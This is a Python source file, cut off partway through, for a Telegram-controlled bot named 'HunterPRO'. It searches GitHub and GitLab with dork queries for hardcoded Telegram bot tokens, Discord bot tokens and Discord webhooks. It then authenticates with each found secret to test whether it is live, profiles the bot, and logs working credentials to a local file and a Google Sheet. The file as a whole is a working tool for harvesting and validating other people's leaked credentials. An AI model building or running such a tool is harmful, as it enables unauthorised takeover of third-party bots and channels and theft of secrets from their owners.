import os
import re
import io
import csv
import sys
import html
import time
import json
import base64
import random
import signal
import urllib.parse
import threading
import traceback
import faulthandler
from typing import List, Dict, Optional, Tuple, Any, Set
from datetime import datetime
from collections import Counter

try:
    from zoneinfo import ZoneInfo
    KYIV_TZ = ZoneInfo("Europe/Kyiv")
except Exception:
    KYIV_TZ = None

import requests
import telebot
from telebot import types, apihelper
from flask import Flask, jsonify, render_template_string

import gspread
from google.oauth2.service_account import Credentials


# =====================================================================
# 1. НАСТРОЙКИ И КОНФИГУРАЦИЯ (Environment Variables)
# =====================================================================
GITHUB_TOKEN = os.getenv("GITHUB_TOKEN", "").strip()
GITLAB_TOKEN = os.getenv("GITLAB_TOKEN", "").strip()
CONTROL_BOT_TOKEN = os.getenv("CONTROL_BOT_TOKEN", "").strip()
ADMIN_ID_RAW = os.getenv("ADMIN_ID", "0").strip()

try:
    ADMIN_ID = int(ADMIN_ID_RAW)
except ValueError:
    ADMIN_ID = 0

GOOGLE_CREDS_B64 = os.getenv("GOOGLE_CREDS_B64", "").strip()
GOOGLE_CREDS_JSON_RAW = os.getenv("GOOGLE_CREDS_JSON", "").strip()
SPREADSHEET_ID = os.getenv("SPREADSHEET_ID", "").strip()
SHEET_NAME = os.getenv("SHEET_NAME", "").strip()

SEEN_DB_FILE = os.getenv("SEEN_DB_FILE", "seen_tokens.txt")
LIVE_DB_FILE = os.getenv("LIVE_DB_FILE", "live_tokens.json")

MAX_LOG_LINES = 15
MAX_SEEN_LINES = 15000
GITHUB_PACING_SLEEP = 7.5
TARGET_TIMEOUT = (2.5, 4.5)

if not CONTROL_BOT_TOKEN:
    raise RuntimeError("Не задана переменная окружения CONTROL_BOT_TOKEN!")

bot = telebot.TeleBot(CONTROL_BOT_TOKEN, threaded=True, num_threads=6)
app = Flask(__name__)

search_session = requests.Session()
search_session.headers.update({
    "User-Agent": "HunterPRO-Scanner/9.3 (+https://github.com)",
    "Accept": "application/json",
})


# =====================================================================
# 2. ВРЕМЯ ПО КИЕВУ, СИГНАЛЫ ОС И СУПЕР-ОТЛАДКА ([TRACE])
# =====================================================================
def now_kyiv() -> datetime:
    if KYIV_TZ is not None:
        return datetime.now(KYIV_TZ)
    return datetime.now()


def kyiv_time_str(fmt: str = "%H:%M:%S") -> str:
    return now_kyiv().strftime(fmt)


def format_time(seconds: Optional[float]) -> str:
    if not seconds or seconds < 0:
        return "00:00:00"
    total = int(seconds)
    minutes, sec = divmod(total, 60)
    hours, minutes = divmod(minutes, 60)
    return f"{hours:02d}:{minutes:02d}:{sec:02d}"


def trace(msg: str) -> None:
    th_name = threading.current_thread().name
    print(f"[{kyiv_time_str('%H:%M:%S.%f')[:-3]}] [TRACE:{th_name}] {msg}", flush=True)


def _install_signal_handlers() -> None:
    def _on_sig(signum, frame):
        print(
            f"[{kyiv_time_str('%H:%M:%S')}] [SIGNAL] Получен сигнал {signum} (PID={os.getpid()})",
            flush=True,
        )
        if signum == signal.SIGTERM:
            sys.exit(0)

    for sig_name in ("SIGTERM", "SIGINT"):
        sig = getattr(signal, sig_name, None)
        if sig is not None:
            try:
                signal.signal(sig, _on_sig)
            except Exception:
                pass


def _install_thread_excepthook() -> None:
    def _hook(args):
        print(
            f"[{kyiv_time_str('%H:%M:%S')}] [THREAD_CRASH] {args.thread.name}: {args.exc_type.__name__}: {args.exc_value}",
            flush=True,
        )
        traceback.print_exception(args.exc_type, args.exc_value, args.exc_traceback)

    if hasattr(threading, "excepthook"):
        threading.excepthook = _hook


_install_signal_handlers()
_install_thread_excepthook()


# =====================================================================
# 3. РЕГУЛЯРНЫЕ ВЫРАЖЕНИЯ, РЕЖИМЫ ОХОТЫ И СЛОВАРИ
# =====================================================================
TG_TOKEN_RE = re.compile(
    r"\b\d{8,11}:AA[A-Za-z0-9_-]{32,34}\b|\b\d{8,11}:[A-Za-z0-9_-]{35}\b"
)
DISCORD_TOKEN_RE = re.compile(
    r"\b[MN][A-Za-z\d]{23,27}\.[\w-]{6}\.[\w-]{27,38}\b"
)
DISCORD_WEBHOOK_RE = re.compile(
    r"https://(?:ptb\.|canary\.)?discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_-]+"
)

# Запросы нацелены на файлы, где реально хардкодят токены (конфиги, .env, прямые URL)
ALL_DORKS = [
    '"api.telegram.org/bot" language:Python',
    '"api.telegram.org/bot" language:JavaScript',
    '"api.telegram.org/bot" language:PHP',
    '":AA" filename:.env',
    '":AA" filename:config.py',
    '":AA" filename:settings.py',
    '":AA" filename:config.json',
    '":AA" filename:bot.py',
    '":AA" filename:main.py',
    '"discord.com/api/webhooks/" language:Python',
    '"discord.com/api/webhooks/" language:JavaScript',
    '"discord.com/api/webhooks/" filename:.env',
    '"discord.com/api/webhooks/" filename:config.json',
    '"DISCORD_TOKEN" filename:.env',
    '"DISCORD_BOT_TOKEN" filename:.env',
]

TG_DORKS = [
    '"api.telegram.org/bot" language:Python',
    '"api.telegram.org/bot" language:JavaScript',
    '"api.telegram.org/bot" language:PHP',
    '":AA" filename:.env',
    '":AA" filename:config.py',
    '":AA" filename:settings.py',
    '":AA" filename:config.json',
    '":AA" filename:bot.py',
    '":AA" filename:main.py',
    '":AA" filename:index.js',
    '"BOT_TOKEN" ":AA" language:Python',
    '"TeleBot(" ":AA" language:Python',
]

DC_DORKS = [
    '"discord.com/api/webhooks/" language:Python',
    '"discord.com/api/webhooks/" language:JavaScript',
    '"discord.com/api/webhooks/" filename:.env',
    '"discord.com/api/webhooks/" filename:config.json',
    '"discord.com/api/webhooks/" filename:config.py',
    '"DISCORD_TOKEN" filename:.env',
    '"DISCORD_BOT_TOKEN" filename:.env',
    '"DISCORD_TOKEN" filename:config.py',
    '"DISCORD_TOKEN" filename:config.json',
    '"client.login(" language:JavaScript',
]

CONFIG_DORKS = [
    '":AA" filename:.env',
    '"BOT_TOKEN" filename:.env',
    '"TELEGRAM_BOT_TOKEN" filename:.env',
    '"DISCORD_TOKEN" filename:.env',
    '"discord.com/api/webhooks/" filename:.env',
    '":AA" filename:config.py',
    '"BOT_TOKEN" filename:config.py',
    '":AA" filename:settings.py',
    '":AA" filename:config.json',
    '"discord.com/api/webhooks/" filename:config.json',
]

NOISE_FILTERS = (
    "NOT YOUR_TOKEN NOT token_here NOT placeholder NOT example_token NOT dummy"
)

SKIP_REPOS_SUBSTRINGS = (
    "ossf/malicious-packages",
    "malicious-packages",
    "advisories",
    "cve-",
)

HUNT_MODES = {
    "all": "Всё подряд",
    "tg": "Только Telegram",
    "dc": "Только Discord / Webhooks",
    "env": "Фокус на .env / config",
}

FILTER_MODES = {
    "all": "Все живые",
    "no_scam": "Только не-скам",
    "tg_only": "Только Telegram",
}

HACKER_PHRASES = [
    "Сканирую GitHub и GitLab...",
    "Проверяю окна лимитов API...",
    "Анализирую фрагменты кода...",
    "Сверяю найденные ключи с базой...",
    "Проверяю webhook и активность ботов...",
    "Собираю досье по найденным целям...",
    "Фильтрую шаблоны и примеры...",
    "Обновляю телеметрию поиска...",
]

SPINNERS = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]

SCAM_KEYWORDS = [
    "support", "security", "crypto", "giveaway", "bonus",
    "airdrop", "check", "verify", "official", "help",
    "проверка", "гарант", "escrow", "drain", "stealer", "seed", "wallet"
]


# =====================================================================
# 4. СОСТОЯНИЕ, ОЧЕРЕДИ РУЧНОЙ ПРОВЕРКИ И БЛОКИРОВКИ
# =====================================================================
db_lock = threading.RLock()
sheets_lock = threading.Lock()
state_lock = threading.RLock()
alert_lock = threading.Lock()

search_state: Dict[str, Any] = {
    "is_searching": False,
    "stop_requested": False,
    "limit_live": 5,
    "filter_mode": "all",
    "hunt_mode": "all",
    "found_live_current": 0,
    "skipped_by_filter": 0,
    "checked_tokens": 0,
    "dead_tokens": 0,
    "scam_tokens": 0,
    "tg_found": 0,
    "dc_found": 0,
    "wh_found": 0,
    "start_time": None,
    "current_query": "Ожидание запуска...",
    "status_text": "Ожидание...",
    "logs": [],
    "phrase": "Готов к работе",
    "_last_manual_token": None,
    "_dork_cursor": 0,
    "_ui_msg_id": None,
    "_ui_edit_failures": 0,
    "_last_ui_rendered_text": "",
}

awaiting_manual_check: Dict[int, float] = {}
sent_critical_alerts: Set[str] = set()

_cached_worksheet = None
_sheets_last_error = ""
_sheets_last_attempt_ts = 0.0


def is_admin(chat_id: Optional[int], user_id: Optional[int] = None) -> bool:
    if ADMIN_ID <= 0:
        return True
    if chat_id == ADMIN_ID:
        return True
    if user_id is not None and user_id == ADMIN_ID:
        return True
    return False


def add_log(text: str, print_stdout: bool = True) -> None:
    time_str = kyiv_time_str("%H:%M:%S")
    clean_text = str(text).replace("\n", " ").strip()
    log_entry = f"[{time_str}] {clean_text}"
    with state_lock:
        search_state["logs"].append(log_entry)
        if len(search_state["logs"]) > MAX_LOG_LINES:
            search_state["logs"] = search_state["logs"][-MAX_LOG_LINES:]
    if print_stdout:
        print(log_entry, flush=True)


def set_status(status: str, query: Optional[str] = None) -> None:
    with state_lock:
        search_state["status_text"] = status
        if query is not None:
            search_state["current_query"] = query


def get_state_snapshot() -> Dict[str, Any]:
    with state_lock:
        elapsed = (
            time.time() - search_state["start_time"]
            if search_state["start_time"]
            else 0
        )
        return {
            "is_searching": search_state["is_searching"],
            "stop_requested": search_state["stop_requested"],
            "limit_live": search_state["limit_live"],
            "filter_mode": search_state["filter_mode"],
            "hunt_mode": search_state["hunt_mode"],
            "found_live_current": search_state["found_live_current"],
            "skipped_by_filter": search_state["skipped_by_filter"],
            "checked_tokens": search_state["checked_tokens"],
            "dead_tokens": search_state["dead_tokens"],
            "scam_tokens": search_state["scam_tokens"],
            "tg_found": search_state["tg_found"],
            "dc_found": search_state["dc_found"],
            "wh_found": search_state["wh_found"],
            "elapsed_seconds": elapsed,
            "time": format_time(elapsed),
            "current_query": search_state["current_query"],
            "status_text": search_state["status_text"],
            "logs": list(search_state["logs"]),
            "phrase": search_state["phrase"],
        }


def notify_critical_error(alert_key: str, title: str, details: str) -> None:
    add_log(f"🚨 {title}: {details}")
    with alert_lock:
        if alert_key in sent_critical_alerts:
            return
        sent_critical_alerts.add(alert_key)

    target_chat = ADMIN_ID if ADMIN_ID > 0 else None
    if not target_chat:
        return

    safe_title = html.escape(title)
    safe_details = html.escape(details)
    text = (
        f"🚨 <b>КРИТИЧЕСКОЕ ПРЕДУПРЕЖДЕНИЕ</b>\n\n"
        f"<b>{safe_title}</b>\n"
        f"<code>{safe_details}</code>\n\n"
        f"<i>Повторное оповещение по этой проблеме подавлено до восстановления.</i>"
    )
    try:
        bot.send_message(
            target_chat,
            text,
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
    except Exception as send_err:
        trace(f"Не удалось отправить алерт админу: {send_err}")


def reset_critical_alert(alert_key: str) -> None:
    with alert_lock:
        sent_critical_alerts.discard(alert_key)


# =====================================================================
# 5. GOOGLE SHEETS (ПОДКЛЮЧЕНИЕ, АВТО-РЕКОННЕКТ И ДИАГНОСТИКА)
# =====================================================================
def _extract_spreadsheet_id(raw_value: str) -> str:
    val = (raw_value or "").strip()
    if not val:
        return ""
    match = re.search(r"/spreadsheets/d/([a-zA-Z0-9-_]+)", val)
    if match:
        return match.group(1)
    return val


def _parse_google_credentials() -> Dict[str, Any]:
    raw_source = GOOGLE_CREDS_B64 or GOOGLE_CREDS_JSON_RAW
    if not raw_source:
        raise ValueError("Не заданы GOOGLE_CREDS_B64 или GOOGLE_CREDS_JSON")

    cleaned = raw_source.strip().strip('"').strip("'")

    if cleaned.startswith("{"):
        try:
            data = json.loads(cleaned)
            if isinstance(data, dict):
                if "private_key" in data and isinstance(data["private_key"], str):
                    data["private_key"] = data["private_key"].replace("\\n", "\n")
                return data
        except Exception:
            pass

    b64_clean = re.sub(r"\s+", "", cleaned)
    missing_padding = len(b64_clean) % 4
    if missing_padding:
        b64_clean += "=" * (4 - missing_padding)

    try:
        decoded_bytes = base64.b64decode(b64_clean)
        decoded_str = decoded_bytes.decode("utf-8-sig").strip()
        data = json.loads(decoded_str)
        if not isinstance(data, dict):
            raise ValueError("Расшифрованный JSON не является объектом")
        if "private_key" in data and isinstance(data["private_key"], str):
            data["private_key"] = data["private_key"].replace("\\n", "\n")
        return data
    except Exception as exc:
        raise ValueError(f"Не удалось прочитать ключи Google Service Account: {exc}")


def get_google_worksheet(force_reconnect: bool = False):
    global _cached_worksheet, _sheets_last_error, _sheets_last_attempt_ts

    clean_sheet_id = _extract_spreadsheet_id(SPREADSHEET_ID)
    if not clean_sheet_id:
        _sheets_last_error = "Не задан или пуст SPREADSHEET_ID"
        return None

    with sheets_lock:
        if _cached_worksheet is not None and not force_reconnect:
            return _cached_worksheet

        now_ts = time.time()
        if not force_reconnect and _sheets_last_error and (now_ts - _sheets_last_attempt_ts) < 20.0:
            return None

        _sheets_last_attempt_ts = now_ts
        try:
            creds_dict = _parse_google_credentials()
            client_email = creds_dict.get("client_email", "неизвестный email")
            scopes = [
                "https://www.googleapis.com/auth/spreadsheets",
                "https://www.googleapis.com/auth/drive",
            ]
            creds = Credentials.from_service_account_info(creds_dict, scopes=scopes)
            client = gspread.authorize(creds)

            try:
                spreadsheet = client.open_by_key(clean_sheet_id)
            except gspread.exceptions.APIError as api_exc:
                err_txt = str(api_exc)
                if "403" in err_txt or "PERMISSION_DENIED" in err_txt:
                    raise RuntimeError(
                        f"Нет доступа к таблице! Дай доступ 'Редактор' для: {client_email}"
                    )
                if "404" in err_txt or "NOT_FOUND" in err_txt:
                    raise RuntimeError(
                        f"Таблица с ID '{clean_sheet_id}' не найдена (проверь SPREADSHEET_ID)"
                    )
                raise

            if SHEET_NAME:
                try:
                    worksheet = spreadsheet.worksheet(SHEET_NAME)
                except gspread.exceptions.WorksheetNotFound:
                    avail = [ws.title for ws in spreadsheet.worksheets()]
                    add_log(f"⚠️ Лист '{SHEET_NAME}' не найден (доступны: {avail}), беру первый лист")
                    worksheet = spreadsheet.sheet1
            else:
                worksheet = spreadsheet.sheet1

            first_row = worksheet.row_values(1)
            if not first_row:
                worksheet.append_row(
                    [
                        "Время",
                        "Платформа",
                        "Имя / Цель",
                        "Токен / URL",
                        "Источник",
                        "Скам?",
                    ],
                    value_input_option="USER_ENTERED",
                )

            _cached_worksheet = worksheet
            _sheets_last_error = ""
            reset_critical_alert("sheets_error")
            add_log(f"☁️ Google Таблица подключена: '{spreadsheet.title}' -> '{worksheet.title}'")
            return _cached_worksheet

        except Exception as exc:
            _cached_worksheet = None
            _sheets_last_error = str(exc) or exc.__class__.__name__
            notify_critical_error(
                "sheets_error",
                "Ошибка подключения к Google Таблице",
                _sheets_last_error,
            )
            return None


def save_to_google_sheets(data: Dict[str, Any]) -> Tuple[bool, str]:
    clean_sheet_id = _extract_spreadsheet_id(SPREADSHEET_ID)
    if not clean_sheet_id:
        return False, "Не задан SPREADSHEET_ID"
    if not GOOGLE_CREDS_B64 and not GOOGLE_CREDS_JSON_RAW:
        return False, "Не заданы GOOGLE_CREDS_B64 / GOOGLE_CREDS_JSON"

    with sheets_lock:
        worksheet = get_google_worksheet(force_reconnect=False)
        if worksheet is None:
            return False, _sheets_last_error or "Не удалось открыть лист таблицы"

        timestamp = kyiv_time_str("%Y-%m-%d %H:%M:%S")
        row = [
            timestamp,
            str(data.get("type", "")),
            str(data.get("bot", "")),
            str(data.get("token", "")),
            str(data.get("url", "")),
            "Да" if data.get("scam") else "Нет",
        ]

        try:
            worksheet.append_row(row, value_input_option="USER_ENTERED")
            reset_critical_alert("sheets_write_error")
            add_log("☁️ Записано в Google Таблицу!")
            return True, "OK"
        except Exception as exc:
            err_msg = str(exc) or exc.__class__.__name__
            add_log(f"⚠️ Переподключаюсь к Google Таблице ({err_msg[:35]})...")
            worksheet = get_google_worksheet(force_reconnect=True)
            if worksheet is not None:
                try:
                    worksheet.append_row(row, value_input_option="USER_ENTERED")
                    reset_critical_alert("sheets_write_error")
                    add_log("☁️ Записано в Google Таблицу после реконнекта!")
                    return True, "OK"
                except Exception as retry_exc:
                    retry_msg = str(retry_exc) or retry_exc.__class__.__name__
                    notify_critical_error(
                        "sheets_write_error",
                        "Ошибка записи строки в Google Таблицу",
                        retry_msg,
                    )
                    return False, retry_msg
            return False, _sheets_last_error or err_msg


def test_google_sheets_connection() -> str:
    global _cached_worksheet
    with sheets_lock:
        _cached_worksheet = None

    ws = get_google_worksheet(force_reconnect=True)
    if ws is None:
        return f"❌ <b>Ошибка подключения:</b>\n<code>{html.escape(_sheets_last_error or 'Неизвестная ошибка')}</code>"

    try:
        test_row = [
            kyiv_time_str("%Y-%m-%d %H:%M:%S"),
            "TEST",
            "HunterPRO_Check",
            "Тестовая запись проверки связи",
            "manual-test",
            "Нет",
        ]
        ws.append_row(test_row, value_input_option="USER_ENTERED")
        return (
            f"✅ <b>Google Таблица работает!</b>\n"
            f"• Документ: <code>{html.escape(ws.spreadsheet.title)}</code>\n"
            f"• Лист: <code>{html.escape(ws.title)}</code>\n"
            f"• Тестовая строка успешно добавлена."
        )
    except Exception as exc:
        err_txt = str(exc) or exc.__class__.__name__
        return f"⚠️ <b>Лист открыт, но запись не прошла:</b>\n<code>{html.escape(err_txt)}</code>"


# =====================================================================
# 6. ЛОКАЛЬНАЯ БАЗА ДАННЫХ (seen_tokens.txt и live_tokens.json)
# =====================================================================
def load_seen_tokens() -> Set[str]:
    with db_lock:
        if not os.path.exists(SEEN_DB_FILE):
            return set()
        try:
            with open(SEEN_DB_FILE, "r", encoding="utf-8") as f:
                return {line.strip() for line in f if line.strip()}
        except Exception as exc:
            add_log(f"⚠️ Ошибка чтения {SEEN_DB_FILE}: {str(exc)[:30]}")
            return set()


def append_seen_token(token: str) -> None:
    if not token:
        return
    with db_lock:
        try:
            with open(SEEN_DB_FILE, "a", encoding="utf-8") as f:
                f.write(f"{token}\n")
            if os.path.exists(SEEN_DB_FILE):
                with open(SEEN_DB_FILE, "r", encoding="utf-8") as f:
                    lines = [ln.strip() for ln in f if ln.strip()]
                if len(lines) > MAX_SEEN_LINES:
                    trimmed = lines[-MAX_SEEN_LINES:]
                    with open(SEEN_DB_FILE, "w", encoding="utf-8") as f:
                        f.write("\n".join(trimmed) + "\n")
        except Exception as exc:
            add_log(f"⚠️ Ошибка записи в {SEEN_DB_FILE}: {str(exc)[:30]}")


def clear_seen_tokens() -> None:
    with db_lock:
        try:
            with open(SEEN_DB_FILE, "w", encoding="utf-8") as f:
                f.write("")
        except Exception as exc:
            add_log(f"⚠️ Ошибка очистки {SEEN_DB_FILE}: {str(exc)[:30]}")


def load_live_tokens() -> List[Dict[str, Any]]:
    with db_lock:
        if not os.path.exists(LIVE_DB_FILE):
            return []
        try:
            with open(LIVE_DB_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data if isinstance(data, list) else []
        except Exception as exc:
            add_log(f"⚠️ Ошибка чтения {LIVE_DB_FILE}: {str(exc)[:30]}")
            return []


def save_live_token(token_data: Dict[str, Any], sync_sheets: bool = True) -> bool:
    added = False
    with db_lock:
        live_list = []
        if os.path.exists(LIVE_DB_FILE):
            try:
                with open(LIVE_DB_FILE, "r", encoding="utf-8") as f:
                    loaded = json.load(f)
                    if isinstance(loaded, list):
                        live_list = loaded
            except Exception:
                live_list = []

        if not any(item.get("token") == token_data.get("token") for item in live_list):
            enriched = dict(token_data)
            enriched.setdefault("found_at", kyiv_time_str("%Y-%m-%d %H:%M:%S"))
            live_list.append(enriched)
            try:
                with open(LIVE_DB_FILE, "w", encoding="utf-8") as f:
                    json.dump(live_list, f, ensure_ascii=False, indent=4)
                added = True
            except Exception as exc:
                add_log(f"❌ Ошибка сохранения {LIVE_DB_FILE}: {str(exc)[:30]}")

    if added and sync_sheets:
        threading.Thread(
            target=save_to_google_sheets,
            args=(token_data,),
            name="SheetsSave",
            daemon=True,
        ).start()
    return added


# =====================================================================
# 7. ПРОВЕРКА ТОКЕНОВ И ВЕБХУКОВ (ПРЯМОЙ ВЫЗОВ + ПОШАГОВЫЙ TRACE)
# =====================================================================
def _direct_get_json(
    full_url: str,
    headers: Optional[Dict[str, str]] = None,
    timeout: Tuple[float, float] = TARGET_TIMEOUT,
) -> Tuple[int, Optional[Dict[str, Any]], Optional[str]]:
    req_headers = {
        "User-Agent": "HunterPRO-Verifier/9.3",
        "Accept": "application/json",
        "Connection": "close",
    }
    if headers:
        req_headers.update(headers)

    t0 = time.time()
    try:
        resp = requests.get(
            full_url,
            headers=req_headers,
            timeout=timeout,
            allow_redirects=False,
        )
        status = resp.status_code
        raw_text = resp.content[:65536].decode("utf-8", errors="ignore")
        resp.close()
        dt = time.time() - t0
        trace(f"HTTP {status} за {dt:.2f}с -> {full_url[:70]}")

        if status != 200:
            return status, None, f"HTTP {status}"

        try:
            data = json.loads(raw_text)
            if isinstance(data, dict):
                return 200, data, None
            return 200, None, "non-dict json"
        except Exception:
            return 200, None, "bad json"

    except requests.Timeout:
        dt = time.time() - t0
        trace(f"TIMEOUT за {dt:.2f}с -> {full_url[:70]}")
        return 0, None, "таймаут"
    except requests.ConnectionError as c_exc:
        dt = time.time() - t0
        short_c = str(c_exc).splitlines()[0][:28] if str(c_exc) else "сеть"
        trace(f"CONN_ERR за {dt:.2f}с ({short_c}) -> {full_url[:70]}")
        return 0, None, f"сеть:{short_c}"
    except requests.RequestException as r_exc:
        dt = time.time() - t0
        short_r = str(r_exc).splitlines()[0][:28] if str(r_exc) else "req_err"
        trace(f"REQ_ERR за {dt:.2f}с ({short_r}) -> {full_url[:70]}")
        return 0, None, f"req:{short_r}"
    except Exception as exc:
        dt = time.time() - t0
        trace(f"ERR за {dt:.2f}с ({exc}) -> {full_url[:70]}")
        return 0, None, f"err:{str(exc)[:20]}"


def check_telegram_token(token: str) -> Tuple[bool, Optional[str], bool, str, Optional[str]]:
    trace("TG 1/4: getMe")
    t0 = time.time()
    code, payload, err = _direct_get_json(
        f"https://api.telegram.org/bot{token}/getMe",
        timeout=TARGET_TIMEOUT,
    )
    dt = time.time() - t0

    if code == 429:
        return False, None, False, "", f"rate limit 429 ({dt:.1f}с)"
    if code in (401, 404):
        return False, None, False, "", f"невалидный {code} ({dt:.1f}с)"
    if code != 200 or not isinstance(payload, dict):
        return False, None, False, "", f"{err or f'HTTP {code}'} ({dt:.1f}с)"

    if not (payload.get("ok") and isinstance(payload.get("result"), dict)):
        desc = str(payload.get("description") or "невалидный")[:30]
        return False, None, False, "", f"{desc} ({dt:.1f}с)"

    result = payload["result"]
    username = result.get("username") or result.get("first_name") or "UnknownBot"
    first_name = str(result.get("first_name", "")).lower()
    is_scam = any(
        word in first_name or word in str(username).lower()
        for word in SCAM_KEYWORDS
    )

    desc_text = "Нет описания"
    cmds_text = "Нет команд"
    wh_text = "Webhook не задан"

    trace("TG 2/4: getMyDescription")
    _, d_data, _ = _direct_get_json(
        f"https://api.telegram.org/bot{token}/getMyDescription",
        timeout=(1.5, 2.5),
    )
    if isinstance(d_data, dict) and isinstance(d_data.get("result"), dict):
        raw_desc = d_data["result"].get("description")
        if raw_desc:
            desc_text = html.escape(str(raw_desc).strip()[:200])

    trace("TG 3/4: getMyCommands")
    _, c_data, _ = _direct_get_json(
        f"https://api.telegram.org/bot{token}/getMyCommands",
        timeout=(1.5, 2.5),
    )
    if isinstance(c_data, dict) and isinstance(c_data.get("result"), list):
        parsed = [
            html.escape(f"/{c.get('command', '')}")
            for c in c_data["result"][:10]
            if isinstance(c, dict) and c.get("command")
        ]
        if parsed:
            cmds_text = ", ".join(parsed)

    trace("TG 4/4: getWebhookInfo")
    _, wh_data, _ = _direct_get_json(
        f"https://api.telegram.org/bot{token}/getWebhookInfo",
        timeout=(1.5, 2.5),
    )
    if isinstance(wh_data, dict) and isinstance(wh_data.get("result"), dict):
        wh_res = wh_data["result"]
        wh_url = str(wh_res.get("url") or "").strip()
        pending = int(wh_res.get("pending_update_count") or 0)
        last_err = str(wh_res.get("last_error_message") or "").strip()
        if wh_url:
            wh_text = f"<code>{html.escape(wh_url[:90])}</code> (очередь: {pending})"
            if last_err:
                wh_text += f"\n⚠️ <b>Ошибка WH:</b> <code>{html.escape(last_err[:90])}</code>"
        else:
            wh_text = f"Не задан (очередь: {pending})"

    dossier = (
        f"📝 <b>Био:</b> {desc_text}\n"
        f"📜 <b>Команды:</b> {cmds_text}\n"
        f"🌐 <b>Webhook:</b> {wh_text}"
    )
    return True, str(username), is_scam, dossier, None


def check_discord_token(token: str) -> Tuple[bool, Optional[str], bool, str, Optional[str]]:
    trace("DC bot check")
    t0 = time.time()
    code, data, err = _direct_get_json(
        "https://discord.com/api/v10/users/@me",
        headers={"Authorization": f"Bot {token}"},
        timeout=TARGET_TIMEOUT,
    )
    dt = time.time() - t0
    if code == 200 and isinstance(data, dict):
        username = data.get("username") or "DiscordBot"
        discriminator = data.get("discriminator")
        display_name = (
            f"{username}#{discriminator}"
            if discriminator and discriminator != "0"
            else str(username)
        )
        is_scam = any(word in display_name.lower() for word in SCAM_KEYWORDS)
        return True, display_name, is_scam, "🤖 Discord Bot Token активен", None
    return False, None, False, "", f"{err or f'HTTP {code}'} ({dt:.1f}с)"


def check_discord_webhook(webhook_url: str) -> Tuple[bool, Optional[str], bool, str, Optional[str]]:
    trace("DC webhook check")
    t0 = time.time()
    code, data, err = _direct_get_json(
        webhook_url,
        timeout=TARGET_TIMEOUT,
    )
    dt = time.time() - t0
    if code == 200 and isinstance(data, dict):
        name = data.get("name") or "Webhook"
        ch_id = data.get("channel_id")
        label = f"{name} (ch:{ch_id})" if ch_id else str(name)
        return True, label, True, "🪝 Активный Discord Webhook", None
    return False, None, False, "", f"{err or f'HTTP {code}'} ({dt:.1f}с)"


def check_finding_direct(
    f_type: str, target: str
) -> Tuple[bool, Optional[str], bool, str, Optional[str]]:
    if f_type == "Telegram":
        return check_telegram_token(target)
    if f_type == "Discord":
        return check_discord_token(target)
    if f_type == "Webhook":
        return check_discord_webhook(target)
    return False, None, False, "", "unknown type"


def manual_check_target(raw_input: str) -> Tuple[str, Optional[Dict[str, Any]]]:
    cleaned = raw_input.strip()

    wh_match = DISCORD_WEBHOOK_RE.search(cleaned)
    tg_match = TG_TOKEN_RE.search(cleaned)
    dc_match = DISCORD_TOKEN_RE.search(cleaned)

    if wh_match:
        target = wh_match.group(0).strip()
        f_type = "Webhook"
    elif tg_match:
        target = tg_match.group(0).strip()
        f_type = "Telegram"
    elif dc_match:
        target = dc_match.group(0).strip()
        f_type = "Discord"
    else:
        return (
            "⚠️ <b>Не удалось распознать ключ или webhook.</b>\n"
            "Пришли формат Telegram-токена (<code>123456789:AA...</code>), "
            "Discord Bot Token или ссылку <code>https://discord.com/api/webhooks/...</code>.",
            None,
        )

    try:
        is_live, label, is_scam, dossier, err_reason = check_finding_direct(f_type, target)
    except Exception as exc:
        traceback.print_exc()
        is_live, label, is_scam, dossier, err_reason = (
            False,
            None,
            False,
            "",
            f"сбой:{str(exc)[:18]}",
        )

    safe_type = html.escape(f_type)
    safe_target = html.escape(target)
    safe_label = html.escape(str(label or "Неизвестно"))

    if not is_live:
        reason_line = f"\nПричина: <code>{html.escape(err_reason)}</code>" if err_reason else ""
        report = (
            f"🧪 <b>Ручная проверка ({safe_type})</b>\n\n"
            f"🔑 Цель: <code>{safe_target}</code>\n"
            f"📡 Статус: ❌ <b>МЁРТВЫЙ / НЕАКТИВЕН</b>{reason_line}"
        )
        return report, None

    scam_badge = "⚠️ СКАМ / ПОДОЗРИТЕЛЬНО" if is_scam else "✅ НОРМ"
    report = (
        f"🧪 <b>Ручная проверка ({safe_type})</b>\n\n"
        f"📡 Статус: 🟢 <b>ЖИВОЙ / АКТИВЕН</b>\n"
        f"🏷 Оценка: <b>{scam_badge}</b>\n"
        f"🤖 Имя / Цель: <b>{safe_label}</b>\n"
        f"🔑 Ключ: <code>{safe_target}</code>\n\n"
        f"📄 <b>Досье:</b>\n{dossier}"
    )

    token_info = {
        "type": f_type,
        "token": target,
        "repo": "manual/check",
        "url": "manual-check",
        "bot": label or "Unknown",
        "scam": is_scam,
    }
    return report, token_info


# =====================================================================
# 8. ПОИСК ПО GITHUB И GITLAB (CODE SEARCH + ДОЧИТКА ФАЙЛОВ)
# =====================================================================
def _sleep_respecting_stop(seconds: float) -> None:
    trace(f"Сон {seconds:.1f}с (с проверкой stop_requested)")
    deadline = time.time() + max(0.0, seconds)
    while time.time() < deadline:
        with state_lock:
            if search_state["stop_requested"]:
                trace("Сон прерван: stop_requested=True")
                break
        time.sleep(0.35)


def _allowed_by_hunt_mode(platform: str, hunt_mode: str) -> bool:
    if hunt_mode == "tg":
        return platform == "Telegram"
    if hunt_mode == "dc":
        return platform in ("Discord", "Webhook")
    return True


def _is_noisy_repo(repo_full_name: str) -> bool:
    low = (repo_full_name or "").lower()
    return any(bad in low for bad in SKIP_REPOS_SUBSTRINGS)


def extract_findings_from_text(
    text: str,
    repo_full_name: str,
    html_url: str,
    seen_tokens: Set[str],
    hunt_mode: str = "all",
    stats_out: Optional[Dict[str, int]] = None,
) -> List[Dict[str, str]]:
    if not text:
        return []

    found: List[Dict[str, str]] = []
    seen_in_batch: Set[str] = set()

    patterns = [
        ("Telegram", TG_TOKEN_RE),
        ("Discord", DISCORD_TOKEN_RE),
        ("Webhook", DISCORD_WEBHOOK_RE),
    ]

    for platform, regex in patterns:
        if not _allowed_by_hunt_mode(platform, hunt_mode):
            continue
        for match in regex.findall(text):
            candidate = match.strip()
            if not candidate:
                continue
            if stats_out is not None:
                stats_out["matched_raw"] = stats_out.get("matched_raw", 0) + 1
            if candidate in seen_tokens:
                if stats_out is not None:
                    stats_out["skipped_seen"] = stats_out.get("skipped_seen", 0) + 1
                continue
            if candidate in seen_in_batch:
                continue
